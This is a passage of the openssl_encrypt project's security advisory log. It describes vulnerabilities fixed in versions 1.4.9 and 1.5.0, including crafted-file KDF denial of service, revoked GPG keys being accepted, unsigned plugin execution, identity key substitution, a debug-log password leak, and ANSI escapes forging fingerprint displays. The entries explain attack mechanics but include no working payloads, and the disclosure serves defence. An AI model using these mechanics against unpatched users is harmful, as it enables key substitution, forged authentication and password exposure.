**Impact:** command execution on the machine running `info` against an untrusted file — but only after the user pastes the reconstructed command into a shell. It is not executed by the tool itself.

**Fixed in 1.4.9:** every value interpolated into the reconstructed command now passes through `shlex.quote()` (via a `_shq()` helper), so a crafted value — including one containing shell metacharacters or embedded newlines — stays a single, inert shell token. Regression-pinned by `test_info_cli_reconstruction_shell_safety_234.py`, which asserts each crafted value survives `shlex.split` as exactly one token.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, do not paste the `info` reconstructed-CLI block for an untrusted file into a shell without inspecting it.

**Disclosure:** tracked as gitlab#234 and GHSA-gw2m-mj6q-59hc (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F35).

### ADVISORY 2026-25: Pre-Authentication Resource Exhaustion via Unbounded KDF Cost in Crafted Files — Resolved

**Severity:** Medium · **CWE-770** (Allocation of Resources Without Limits) / CWE-405 / CWE-1284
**Affected versions:** all releases with the pre-auth memory ceiling, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** several code paths let a crafted file drive unbounded key-derivation cost past the pre-authentication memory ceiling (gitlab#128), OOM-killing or wedging the process before any password is verified:

- **F9 (CWE-1284):** Balloon `parallel_cost` came verbatim from the file's `balloon.parallelism` and was submitted as that many `ThreadPoolExecutor` tasks; the estimator never modeled parallelism, so a value like 10⁸ allocated ~10⁸ `Future`/`_WorkItem` objects during key derivation.
- **F28 (CWE-770):** the decryption-cost estimator modeled only `derivation_config.kdf_config`, but the executor also honors a `kdf_config` shadowed inside `derivation_config.hash_config` (its keys are flattened and `generate_key_independent_xor` reads `hash_config["derivation_config"]["kdf_config"]`); a crafted v14 file hid an Argon2 `memory_cost` of 1 TiB there and the ceiling saw ~0.
- **F29 (CWE-770):** for legacy v1–v3 files the estimator hard-coded `kdf_config = {}` while the executor honors `hash_config['argon2'|'scrypt'|'balloon']`; a v3 file with `argon2.memory_cost = 128 GiB` estimated ~0.
- **F16 (CWE-405):** the recovery path ran a full Argon2id unlock for every recovery slot (up to the array cap) before the slot-set MAC could reject a tampered set, so a crafted file with many expensive slots exhausted CPU/memory pre-authentication.

**Impact:** unauthenticated denial of service — decrypting an attacker-supplied file (including in `--quiet`/unattended mode) could OOM-kill or hang the host before the password is ever checked. No key disclosure or code execution.

**Fixed in 1.4.9:** Balloon `parallel_cost` is hard-capped in `balloon_m` (fail closed) and modeled in the estimator so the ceiling accounts for it; the estimator now folds in the shadowed (F28) and legacy (F29) KDF configs the executor actually consumes; and the recovery path caps the slot count before any KDF work, enforces the memory ceiling per slot, and lowers the per-slot Argon2 memory cap to 1 GiB (F16). Regression-pinned by `test_predecrypt_dos_cluster_233.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, avoid decrypting untrusted files on memory-constrained or unattended hosts.

**Disclosure:** tracked as gitlab#233 and GHSA-phmr-p567-q5g6 (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (findings F9, F16, F28, F29).

### ADVISORY 2026-24: Signature Verification Accepted Revoked and Expired GPG Keys — Resolved

**Severity:** Medium · **CWE-347** (Improper Verification of Cryptographic Signature)
**Affected versions:** all releases using GPG signature verification, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** `gpg_runner.verify_detached` — the single primitive behind plugin signatures (ENFORCE by default), the per-package `PLUGIN.manifest`, and the source-integrity manifest — decided a signature was good from a `VALIDSIG`/`GOODSIG` status line alone, never inspecting the gpg exit status or the `REVKEYSIG`/`EXPKEYSIG`/`EXPSIG` status lines. GnuPG emits `VALIDSIG` *alongside* `REVKEYSIG` for a cryptographically valid signature made by a **revoked** key (and `EXPKEYSIG`/`EXPSIG` for an expired key or an expired signature). So an attacker holding a compromised-then-revoked signing key — or the project key after expiry — still got signatures accepted. The expected-fingerprint check also compared `VALIDSIG`'s signing fingerprint, which may be a subkey, rather than the primary-key fingerprint.

**Impact:** the whole point of revoking a compromised signing key — telling verifiers to stop trusting it — was defeated: a plugin, package manifest, or source-integrity manifest signed by a revoked or expired key still verified, so an unsigned-in-practice plugin from a burned key could be `exec()`'d in the host process. Exploitation requires the attacker to have obtained a once-trusted signing key that has since been revoked or has expired.

**Fixed in 1.4.9:** `verify_detached` now requires both `GOODSIG` and `VALIDSIG`, fails closed on any of `REVKEYSIG`/`EXPKEYSIG`/`EXPSIG`/`ERRSIG`/`BADSIG` and on a non-zero gpg exit status, and binds the expected-fingerprint comparison to `VALIDSIG`'s primary-key fingerprint rather than the possibly-subkey signing fingerprint. Regression-pinned by `test_gpg_verify_revoked_expired_232.py` (mock-based coverage of every status marker plus real-gpg integration tests).

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, treat revocation/expiry of a plugin- or manifest-signing key as not enforced by the tool.

**Disclosure:** tracked as gitlab#232 and GHSA-x38r-8wf3-q9hq (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F36).

### ADVISORY 2026-23: Built-In Plugin Trust Shortcut Executed Unsigned Third-Party Plugins — Resolved

**Severity:** Medium · **CWE-347** (Improper Verification of Cryptographic Signature)
**Affected versions:** all releases with the plugin signature policy, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** the plugin manager's built-in trust check (`_is_builtin_plugin`) used a denylist: it treated every file under the package `plugins/` directory as a trusted built-in — skipping signature verification, the AST scan and the TOCTOU hash pin — *except* the three `user`/`community`/`official` subdirectories. A plugin dropped directly in `plugins/` (top-level `plugins/*.py`) or under any new/unknown subdirectory was therefore trusted and `exec()`'d in the CLI process (which handles passwords, keys and plaintext) on the next `list-plugins`, `encrypt --hsm`, or decryption of a file whose metadata names an HSM plugin. `PLUGIN_DEVELOPMENT.md` directed third-party authors to place their plugin in exactly `openssl_encrypt/plugins/` (top-level), so following the documentation bypassed the ENFORCE-by-default signature policy.

**Impact:** arbitrary code execution from an unsigned plugin under the tool's own trust policy. Preconditions: an attacker (or a well-meaning developer following the old docs) places a `.py` file directly in the package `plugins/` directory or a non-standard subdirectory of it; the H8 owner-only-writable-location check still applies, so the attacker needs write access to that location. The plugin then runs in-process at the next plugin discovery.

**Fixed in 1.4.9:** built-in trust is now an **allowlist** — only the packages that ship with the tool (`examples`, `hsm`, `integrity`, `keyserver`, `pepper`, `steganography`, `telemetry`) are trusted to skip the gate. A file placed directly in the plugin root, in one of the advertised `user`/`community`/`official` drop directories, or in any other/unknown subdirectory now goes through the full signature + AST + hash-pin gate. `PLUGIN_DEVELOPMENT.md` now directs third-party plugins to `plugins/user`. A denylist failed open the moment a shipped-looking name that was not on it appeared; the allowlist fails closed. Regression-pinned by `test_plugin_builtin_trust_scope.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, ensure the package `plugins/` directory contains only the shipped built-in packages and place any third-party plugin under `plugins/user` where it is signature-checked.

**Disclosure:** tracked as gitlab#231 and GHSA-wxx9-p55f-wm34 (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F10).

### ADVISORY 2026-22: Stored Identity Fingerprint Trusted Without Re-Deriving It From the Keys — Resolved

**Severity:** Medium · **CWE-345** (Insufficient Verification of Data Authenticity)
**Affected versions:** all releases with the identity subsystem, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** `Identity.load` read the `fingerprint` field verbatim from an identity's `identity.json` and never re-derived it from the actual public-key `.pem` files, unlike the import path (`import_public`), which calls `check_fingerprint_consistency()` and fails closed. Under the supplied-store threat model (a shared contacts directory, an extracted archive, `--identity-store` / `OPENSSL_ENCRYPT_IDENTITY_STORE` pointing at attacker-controlled files), a store whose `identity.json` claimed a genuine out-of-band-verified fingerprint but whose `.pem` files held **attacker** keys was indistinguishable from a real pinned contact: `identity show` printed the good (claimed) fingerprint while `encrypt --for-identity` encapsulated to the attacker's ML-KEM key (F6); `decrypt_file_asymmetric` verified the ML-DSA signature against the substituted `signing_public.pem` and printed "Signature verified from: &lt;legitimate fingerprint&gt;", so a forged file passed the only authenticity check the format has (F7); and re-importing the real bundle raised no TOFU warning because `add_identity` compared the JSON-claimed fingerprint.

**Impact:** silent key substitution against the identity trust model — a supplied store can redirect encryption to an attacker's key and make forged files display a legitimate signer, with no warning. It does not affect a user's own locally generated identities (whose fingerprints are consistent by construction). Exploitation requires the victim to use an attacker-supplied identity store.

**Fixed in 1.4.9:** `Identity.load` now calls `check_fingerprint_consistency()` and fails closed when the stored fingerprint does not match the fingerprint recomputed from the public keys on disk, so a substituted store entry is rejected (and skipped/reported by `list_identities`) instead of being used under a forged fingerprint. The `add_identity` TOFU key-change check now compares the **recomputed** fingerprint on both sides, so a key substitution is detected from the actual keys (and a legacy-v1 vs v2 format difference for the same keys no longer causes a false positive). Regression-pinned by `test_identity_load_fingerprint_gate_230.py`.

**Note on scope:** this proves that a loaded identity's displayed/used fingerprint matches the keys it ships with; authenticity of the keys themselves still rests on out-of-band fingerprint verification and TOFU pinning (both of which this fix makes reliable). Binding the public-key bytes into the private-key at-rest AEAD's AAD (a separate defense-in-depth hardening against local write access to one's own identity directory) is tracked separately.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, do not treat a fingerprint shown for an identity loaded from a supplied store as authenticated.

**Disclosure:** tracked as gitlab#230 and GHSA-q8p3-7h6h-ghfr (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (findings F6 and F7).

### ADVISORY 2026-21: Crafted File With an Unencrypted Embedded Post-Quantum Private Key Decrypts Under Any Password — Resolved

**Severity:** Medium · **CWE-287** (Improper Authentication)
**Affected versions:** all releases whose format supports embedded post-quantum private keys, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** `decrypt_file` adopted a post-quantum private key embedded in a file's own metadata (`encryption.pqc_private_key`) verbatim whenever `pqc_key_encrypted` was false or absent — and it defaults to `False`. For `mayo-*`/`cross-*`/ML-KEM hybrid algorithms the bulk decryption key derives **only** from that embedded key, so the password-derived key is never consulted. An attacker could craft a self-contained file — a v5 header naming e.g. `mayo-1-hybrid`, an embedded raw private key, `aead_binding:false` and attacker-computed content hashes — that decrypts under **any** password the victim types, printing "integrity verified" and writing attacker-chosen plaintext. The mayo/cross variant needs no liboqs.

**Impact:** an authentication bypass for crafted files: the tool presents attacker-chosen plaintext as an authenticated, password-verified decryption. A user checking whether their password still opens a backup gets a false positive. It does not affect files produced by the tool itself — every store-private-key path marks the embedded key `key_encrypted=True`, so a legitimate file never carries an unencrypted embedded key. Exploitation requires the victim to decrypt an attacker-supplied file.

**Fixed in 1.4.9:** `decrypt_file` now default-denies any file whose metadata carries an embedded PQC private key that is not marked encrypted, enforced *before* any key derivation runs so no plaintext is produced and no password-independent key material is used. A trusted legacy file (should one exist) can still be read by explicitly passing `allow_unencrypted_pqc_key=True`. Regression-pinned by `test_pqc_unencrypted_key_deny_229.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; do not rely on a successful decryption of an untrusted file as proof of its authenticity on earlier versions.

**Disclosure:** tracked as gitlab#229 and GHSA-qqfq-g2cv-j7v3 (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F5).

### ADVISORY 2026-20: D-Bus `EncryptFile` Derived Keys Without Password Stretching — Resolved

**Severity:** High · **CWE-916** (Use of Password Hash With Insufficient Computational Effort)
**Affected versions:** all releases carrying the D-Bus service, up to and including **1.4.8**. **Fixed in 1.4.9.** **1.4.x only** — the D-Bus service was removed on the 1.5.x line.

**Summary:** the D-Bus `CryptoService.EncryptFile` handler hand-built its `hash_config` using flat key names (`sha512_iterations`, `argon2_time_cost`/`argon2_memory_cost`/`argon2_parallelism`, `enable_hkdf`, `balloon_iterations`) that the key-derivation core does not read — it consumes flat hash-round integers (`hash_config['sha256']`) and nested KDF dicts (`hash_config['argon2'] = {'enabled': True, ...}`). As a result no KDF and no hash rounds were ever enabled, and because the dict was non-empty it also defeated the encryptor's "no config → apply the STANDARD template (Argon2id + RandomX + SHA3 rounds)" default. Every file encrypted through the D-Bus service was therefore keyed by a single **unstretched SHA-256** of the password/salt/pepper seed instead of Argon2id (t=3, m=64 MiB, p=4). `quiet=True` suppressed the core's only unstretched-key warning, so the downgrade was silent.

**Impact:** offline password guessing against a file encrypted via the D-Bus service is roughly six to seven orders of magnitude cheaper than the tool's documented protection (~10^10 SHA-256/s on commodity GPUs versus ~10^3/s against Argon2id-64 MiB). Preconditions: the D-Bus service is installed and used to encrypt files (session or system bus), and an affected file reaches an attacker. It does not disclose keys directly or allow code execution; the file's own AEAD integrity is intact — only the work factor protecting the password is lost. Files encrypted through the normal CLI/GUI are unaffected.

**Fixed in 1.4.9:** the key-derivation configuration for the D-Bus path was moved to a dedicated, dbus-free module (`dbus_kdf_config.py`) that builds the config in the exact structure the core consumes — starting from the STANDARD template (always Argon2id-stretched) and mapping D-Bus options to the correct keys. The handler now **fails closed**: it refuses the encryption if the resulting config enables no hash rounds and no memory-hard/iterated KDF (Argon2/scrypt/balloon/RandomX), so no client option combination can produce an unstretched key. Because that mapping newly activates the client's KDF-cost options (previously dead), each cost override is also bounded at the D-Bus boundary: it may only **raise** cost above the STANDARD baseline, up to a ceiling above PARANOID — so a client can neither downgrade the key below STANDARD nor request an unbounded work factor as a denial-of-service (relevant on the root-owned system bus). Regression-pinned by `test_dbus_kdf_stretching_228.py`.

**Mitigation for existing installs:** re-encrypt any files produced through the 1.4.x D-Bus service after upgrading to 1.4.9 (or via the CLI, which was never affected); treat their passwords as exposed to accelerated offline guessing.

**Disclosure:** tracked as gitlab#228 and GHSA-v9r6-grch-fxw7 (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F1).

### ADVISORY 2026-19: A Planted Template File Can Rank Itself First and Downgrade Key Derivation — Resolved

**Severity:** Medium · **CWE-345** (Insufficient Verification of Data Authenticity) / **CWE-732** (Incorrect Permission Assignment for Critical Resource) / **CWE-757** (Selection of Less-Secure Algorithm)
**Affected versions:** all releases with the template subsystem, up to and including **1.4.8** (1.4.x) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).** Scope differs by line: the self-asserted-ranking issue (item 1) is **1.4.x only** — the template-management subsystem (`template list`/`compare`, `template_manager.py`) does not exist on 1.5.x — while the key-derivation downgrade and directory-permission issues (item 2) apply to **both lines** through the `encrypt --template` path.

**Summary:** the template subsystem trusted a template file for two things it should not have. (1) The metadata-bearing format took `security_score`/`security_level` **verbatim from the file** with no recomputation, and `list_templates()` sorts by that score — so a file claiming `"security_score": 99.0` ranked first, ahead of the genuinely strong built-in templates (1.4.x only). (2) A template's `hash_config` was applied to an encryption after only a structural check, with **no floor** on the KDF parameters, so a template could set e.g. `pbkdf2_iterations: 1` with Argon2 disabled — a key-derivation downgrade delivered through the `encrypt --template` interface (both lines). Compounding both, the template directory was created without an explicit mode (typically **0755**, group/other-writable), so another local user could plant a template into it (both lines).

**Impact:** a local user with write access to the template directory could plant a `.json`/`.yaml` template that (a) on 1.4.x advertises a top security rating and sorts to the front of `template list`, and (b) on either line applies weak key derivation to files encrypted with `--template` — making them far cheaper to brute-force. This is a local attack (write access to the template directory is required); it does not disclose keys or allow code execution, and after the fix the operation still proceeds. Rated Medium accordingly.

**Fixed in 1.4.9 / 1.5.0:** on 1.4.x, the self-asserted rating is **recomputed from the actual config on load** (`_recompute_security_rating`), so a file's claimed score/level is always discarded and a config that cannot be analysed scores 0 (ranks last); built-in templates are trusted and analyzer-scored as before. On **both lines**, applying a file template now **warns loudly** when its KDF parameters fall below a floor (no memory-hard KDF — Argon2 ≥ 64 MiB, scrypt N ≥ 16384, or Balloon space_cost ≥ 65536 — and pbkdf2 below the 600 000 OWASP minimum), and the template directory has its group/other **write** bits stripped best-effort on both the template-management path (1.4.x) and the `encrypt --template` read path (both lines; read preserved for multi-user installs), closing the plant-a-template vector.

**Caveat on the KDF warning:** the weak-template warning is **advisory only** — the encryption still proceeds (this is the chosen behaviour, so a deliberately fast/test template is not blocked), and it is written to **stderr**, so in scripted or stderr-redirected use it may go unseen. The load-bearing protection against a *planted* template is therefore the directory-permission tightening; the warning is a second line of defence for a template the owner themselves configured weakly.

**Mitigation for existing installs:** ensure the template directory (`<package>/templates`) is not group/other-writable (`chmod go-w`), and review any non-built-in template files you did not create — a file declaring a high `security_score` with weak `hash_config` (low `pbkdf2_iterations`, no Argon2/scrypt) is the pattern to remove.

**Credit:** found during the security review of the gitlab#167 fix (gitlab#169).

### ADVISORY 2026-18: `identity create --hsm onlykey` Silently Binds the Identity to the YubiKey — Resolved

**Severity:** Medium · **CWE-440** (Expected Behavior Violation) / **CWE-636** (Not Failing Securely)
**Affected versions:** all releases with OnlyKey identity protection, up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** `identity create --hsm onlykey` computed the correct HSM type
(`onlykey`) and used it only for a pre-flight availability check;
`Identity.generate()` had no `hsm_type` parameter and constructed the key
protection service with the `"yubikey"` default. Worse, the identity's recorded
`hsm_config.hsm_type` was never consulted for plugin selection anywhere — both
the private-key encryption (`_encrypt_private_key`) and decryption
(`_decrypt_private_key`) paths also built the service with the bare `"yubikey"`
default. So an OnlyKey selection was silently dropped: plugin selection was
`"yubikey"` at every real key-derivation site.

**Impact:** the identity is bound to a **different hardware trust anchor than
the user selected**. With only an OnlyKey present, creation fails with a
misleading `no Yubikey available` error despite the pre-flight passing. With
both a YubiKey and an OnlyKey present, creation succeeds and the identity is
silently **YubiKey-bound** — recorded, encrypted and decrypted with the YubiKey
plugin — and can never be opened with the OnlyKey the user chose. This is a
wrong-device-binding correctness bug with an availability/data-loss angle: a
user who believes the OnlyKey gates the identity, and later retires or loses the
YubiKey, is locked out. It is not remotely exploitable — there is no adversary,
no key disclosure, and the identity remains protected by a real password + HSM —
so no GHSA/CVE is assigned; it is recorded here for the wrong-trust-anchor and
lockout risk.

**Fixed in 1.4.9 / 1.5.0:** `Identity.generate()` takes an `hsm_type` parameter
(default `"yubikey"` for backward compatibility) and threads it into the
protection service; `identity create` passes the selected device through; and
`_encrypt_private_key` / `_decrypt_private_key` build the service from the
identity's recorded `hsm_config.hsm_type`, so an OnlyKey identity uses the
OnlyKey plugin end to end. The device names in the HSM error messages now
reflect the configured device instead of hardcoding "Yubikey". Existing YubiKey
identities are unaffected: the `"yubikey"` default and the legacy
`hsm_type`-absent fallback both keep selecting the YubiKey plugin.

**Mitigation for existing identities:** if you ran `identity create --hsm
onlykey` (or `onlykey-only`) on an affected release with both a YubiKey and an
OnlyKey attached, the resulting identity is gated by the YubiKey, not the
OnlyKey. Confirm which device unlocks it, and re-create the identity on a fixed
release to bind it to the OnlyKey.

**Credit:** found tracing gitlab#161 during desktop-GUI work; confirmed by a
crypto-lens review (gitlab#218 finding 3).

### ADVISORY 2026-17: File Password Printed in Cleartext by the `--debug` argv Dump for Bundled and Abbreviated Option Spellings — Resolved

**Severity:** Medium · **CWE-532** (Insertion of Sensitive Information into Log File) / **CWE-215** (Insertion of Sensitive Information Into Debugging Code)
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** under `--debug`, the tool prints its own argv, routing
secret-valued options through the `debug_secret()` redaction chokepoint first.
`sanitize_argv_for_debug` selected what to redact by **exact string
membership** in `SECRET_VALUE_CLI_OPTIONS`, plus two special cases:
`--option=value`, and a rule matching a token that literally starts with `-p`.
argparse accepts two further spellings that neither covers.

The `encrypt` subparser declares `-a/--armor`, `-f/--overwrite` and
`-s/--shred` as `store_true` on the same parser as the value-taking
`-p/--password`, so argparse resolves `-apHunter2` to `-a` plus
`-p=Hunter2` — a token that does not start with `-p`. Separately, no parser
sets `allow_abbrev=False`, so an abbreviated long option such as
`--manifest-p` binds `--manifest-password` while matching no set member.

**Impact:** the file password is written to stderr in cleartext, under the
plain `--debug` mode whose own banner states that secrets are redacted (the
loud cleartext warning is reserved for `--debug --unsafe-show-secrets`).
stderr is not a private channel: it reaches terminal scrollback, is merged by
`2>&1`, lands in CI job logs, and the desktop GUI keeps a persistent debug
log. The value bypasses the `debug_secret()` chokepoint entirely.

**Reachability in a released version — measured, not assumed:** the v1.4.8
sanitizer was lifted verbatim from the `v1.4.8` tag and executed:

```
LEAK  ['secret.txt', '-apHunter2']              <- crypt --debug encrypt -i secret.txt -apHunter2
LEAK  ['-ap', 'Hunter2']                        <- crypt --debug encrypt -i secret.txt -ap Hunter2
safe  ['secret.txt', '-p<redacted: 7 bytes>']   <- the only spelling covered
```

The `--manifest-p` variant additionally requires `create-usb`, which is
unreachable before 1.4.9 (gitlab#179), so that one affects no release.

**Fixed in:** 1.4.9 / 1.5.0. Each token is now resolved the way argparse
resolves it before the redaction decision: long options by unambiguous
prefix, short-option bundles by walking the letters until a secret-valued
short option is reached, redacting either the attached remainder or the
following token. Ambiguity fails **closed** — an unresolvable option that
could name a secret is redacted, the opposite of the command scan's default,
because printing a password is worse than redacting a filename.

**Mitigation:** rotate any password used with `--debug` together with a
bundled (`-ap…`, `-afsp…`) or abbreviated (`--passw`, `--pass`) spelling, and
review any retained terminal logs, CI output, or GUI debug logs for it. The
documented `-p PASSWORD` and `-pPASSWORD` forms were always redacted
correctly and are unaffected.

**Disclosure:** found during the follow-up security review of gitlab#177
(argv-layer scanning), which examined the surrounding argv handling after the
initial fix. Tracked as gitlab#209 / GHSA-jgvm-7jxv-cgcc (held until release).

### ADVISORY 2026-16: Post-Quantum Keyfile Written Without Encryption by a Duplicate Code Path — Resolved

**Severity:** Medium · **CWE-312** (Cleartext Storage of Sensitive Information) / **CWE-1041** (Redundant Code)
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** `crypt_cli.py` carried two independent implementations of the
`--pqc-keyfile` save/load logic. Commit `320305ee` added password-wrapping to
the copy that existed at the time; `c41a3a1cb` ("fix for claude code massive
deletions") reconstructed the file and reintroduced the pre-fix plaintext
pattern as a *second* copy; and `aef4ab42` (gitlab#131 / F16,
GHSA-fmjx-p826-6fvr) later upgraded the wrapping to Argon2id, its own commit
message describing "the one write site". The duplicate wrote `private_key` as
bare base64 with no `key_encrypted` marker, and its loader read `private_key`
unconditionally, so a properly wrapped keyfile would have had its AES-GCM
ciphertext base64-decoded and used as if it were the key.

**Impact:** a `.pqc` keyfile written by the duplicate path holds the long-lived
post-quantum private key with **no wrapping at all** — anyone who obtains the
file has the key outright, with no password to brute-force first, which is the
weakness GHSA-fmjx-p826-6fvr was raised to remove. The keyfile was also created
through a bare `open(path, "w")`, so its mode came from the umask (typically
0644) rather than 0600.

**Reachability in a released version — measured, not assumed:** `--pqc-gen-key`
is not accepted by the documented `encrypt` subcommand: `openssl-encrypt
encrypt --pqc-gen-key …` exits 2 with `unrecognized arguments`. But `main()`
selects the subparser route only when the first non-flag token is a subcommand
name, so putting an option *before* the subcommand — `openssl-encrypt -i
file.txt encrypt --overwrite --pqc-gen-key --pqc-keyfile k.pqc --algorithm
ml-kem-768-hybrid` — makes `file.txt` the apparent command, falls through to the
monolithic parser, and **does** run the save path. Verified against the
pre-fix code: exit 0, keyfile written.

What that run produces is a keyfile that is ultimately **wrapped**, at mode
**0644**. Both copies execute in the same invocation: the cleartext writer runs
first inside the `--overwrite` branch, and the Argon2id writer then runs and
overwrites the same path. So the unwrapped private key is written to disk and
replaced moments later, rather than persisting — the exposure is to anyone able
to read the file inside that window, or to recover the freed blocks afterwards,
not to anyone who finds the keyfile later. The 0644 mode, by contrast,
persisted.

A second consequence of the two writers running in sequence: the key saved to
the keyfile is not the key used for the encryption, so a keyfile produced this
way does not correspond to the file produced alongside it. No data is lost —
the file password recovers the plaintext — but the keyfile is useless.

**Fixed in 1.4.9 / 1.5.0:** the duplicate is deleted. `--pqc-gen-key` is now
declared on the real `encrypt` subparser, so the wrapped save path is reachable
as documented; a `--pqc-keyfile` naming a non-existent path without it is
refused with an instruction rather than silently ignored; and the keyfile is
written through `create_secure_file(..., exclusive=True)`, so it is created
0600, a pre-planted symlink or FIFO at that path is refused rather than
followed, and an existing file is never silently clobbered.

**Mitigation for existing keyfiles:** inspect any `.pqc` keyfile you hold. If
it lacks a `key_encrypted` field, the private key inside it is stored in the
clear — treat it as compromised, regenerate the key pair, and re-encrypt
anything protected by it.

**Credit:** found during the source review of gitlab#153 and confirmed by
tracing CLI reachability.

### ADVISORY 2026-15: Contact Stored Under an Own Identity's Name Silently Substitutes Its Keys on Deletion — Resolved

**Severity:** High · **CWE-706** (Use of Incorrectly-Resolved Name or Reference) / **CWE-345**
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**
**Advisory:** [GHSA-8gmx-w9m8-vx7q](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-8gmx-w9m8-vx7q)

**Summary:** `IdentityStore.get_by_name` resolves own identities before
contacts, but `add_identity` chose its destination directory purely from
whether the identity was an own one. Importing a contact whose name matched an
existing own identity created a **shadowed** contact entry — invisible while
the own identity existed, since every lookup resolved the own identity first.
`delete_identity` removed only the first location it found, so deleting the own
identity left the shadow in place and `get_by_name` then resolved to the
contact's keys under a name the user trusts. `identity list` showed both
entries under one name with no disambiguation.

**Impact:** recipient resolution goes through `get_by_name`, so this is a live
key substitution: after the user deletes their own identity — an ordinary
action, e.g. following a key rotation — files encrypted to that name are
encrypted to the attacker's key. The TOFU key-change dialogue fires on the
import, but it is a gate about a *changed key*: it is designed to be passable
with `--allow-key-change`, and it does not fire at all when the fingerprints
match. The desktop GUI's contact-import alias field made this materially easier
to reach, turning "guess a name and get the user past a warning about a bundle
claiming to be their own identity" into "the user types their own identity's
name into a free-text alias box".

**Fixed in 1.4.9 / 1.5.0:** `add_identity` refuses a name that already exists
as the other kind, in both directions and independently of the key-change gate
— a name resolves to one key, so the collision fails closed on its own.
`delete_identity` removes both locations, so a store that already contains a
shadow cannot promote it. `IdentityStore.find_shadowed_names()` reports
colliding names, and `identity list` surfaces them in both its human output and
its `--json` document.

**Mitigation:** upgrade. On an affected version, run `identity list` and look
for a name appearing as both an own identity and a contact; verify any such
contact's fingerprint out of band before deleting anything.

**Remediation note:** `identity delete <name>` removes **both** entries by
default, which is correct for a collision — leaving a resolvable shadow is the
substitution — but destroys the own identity's private keys. Use
`--kind own|contact` to remove one side, and back up the identity store first.

**Disclosure:** internal security review of the contact-import path
(2026-07-26, gitlab#173). **Credit:** internal security review.

### ADVISORY 2026-14: Imported Identity Email Printed Unsanitized Lets ANSI Escapes Forge the Fingerprint Verification Line — Resolved

**Severity:** Medium · **CWE-150** (Improper Neutralization of Escape, Meta, or Control Sequences) / **CWE-20**
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**
**Advisory:** [GHSA-qjr2-x6mr-8xgf](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-qjr2-x6mr-8xgf)

**Summary:** `Identity.import_public` validated the identity `name` but accepted
the `email` field of an imported identity document completely raw, and the CLI
printed it to the terminal unsanitized (`identity import` success output,
`identity list`, `identity show`) — directly above the `Fingerprint:` line. A
JSON string may carry `\u001b` escape sequences (the JSON security validator
rejects only *literal* control characters, whose escaped source text is
printable), so a crafted bundle's email could carry ANSI cursor-movement
sequences that overwrite the genuine fingerprint line with one the victim
trusts. The same class existed on the **keyserver TOFU trust prompt** — which
renders a *remotely fetched* bundle's `name`/`email`/`created_at` raw around
the fingerprint it tells the user to verify out of band, where the bundle's
self-signature is no defence (it verifies against the signing key shipped *in*
the bundle) — on stored identity files read back from disk (an
`--identity-store` directory feeds `list`/`show` and the TOFU key-change
warning with no import-time check), on a signature sidecar
(`signer_fingerprint` printed before any cryptographic check; `algorithm`
echoed by the unsupported-algorithm error pre-verification; and the
display-only `component` name — deliberately excluded from the signed
payload, so any tamperer can rewrite it on a *valid* signature — printed
inside the GOOD-signature verdict block), on a keyserver's raw HTTP error
body reaching the terminal through exception messages, and on error paths
where a rejected identity name or `--alias` was interpolated verbatim into
the `IdentityError` message the CLI echoes.

**Impact:** out-of-band fingerprint comparison is the only authenticity
mechanism the identity design has. An attacker who can deliver an identity
bundle to the victim — the normal contact-exchange flow (`--file`, the GUI's
paste field) or a keyserver response — can forge the fingerprint readout used
for that comparison, enabling exactly the key substitution the TOFU pinning
ceremony exists to surface.

**Fixed in 1.4.9 / 1.5.0:** identity metadata is validated at every boundary —
`import_public`, `Identity.generate` (`identity create --email` is the
producer side: the value is exported verbatim and uploaded), `Identity.load`,
and `PublicKeyBundle` validate `email` (string, ≤ 320 chars, no control
characters), `fingerprint` (colon-separated lowercase hex, the only shape the
tool has ever written), and `created_at` (≤ 64 chars, no controls);
`parse_signature` format-validates `signer_fingerprint`, `algorithm`, and
every `component` name; keyserver HTTP error bodies are truncated and
sanitized; and `identity.json` is read bounded, explicitly UTF-8, and through
the JSON security validator. A display sanitizer
escapes C0 controls, DEL, the C1 range (one-byte CSI introducers included),
backslash (output unambiguity), and the bidi/format controls (honoured by
VTE/Kitty, able to visually reverse an email within its line) at every
terminal display of these fields: the identity CLI, the keyserver trust
prompt and `keyserver search`, the TOFU key-change warning, the
verified-signature sender line, and every identity CLI error path. Escaping
rather than stripping keeps the evidence visible.

**Mitigation:** upgrade. Contacts and cached keyserver bundles imported by
earlier versions with crafted fields are neutralized at display time by the
same sanitizer; re-verify the fingerprint of any contact imported or trusted
via the keyserver prompt on an affected version if the displayed readout was
relied upon.

**Disclosure:** internal security review of the contact-import path
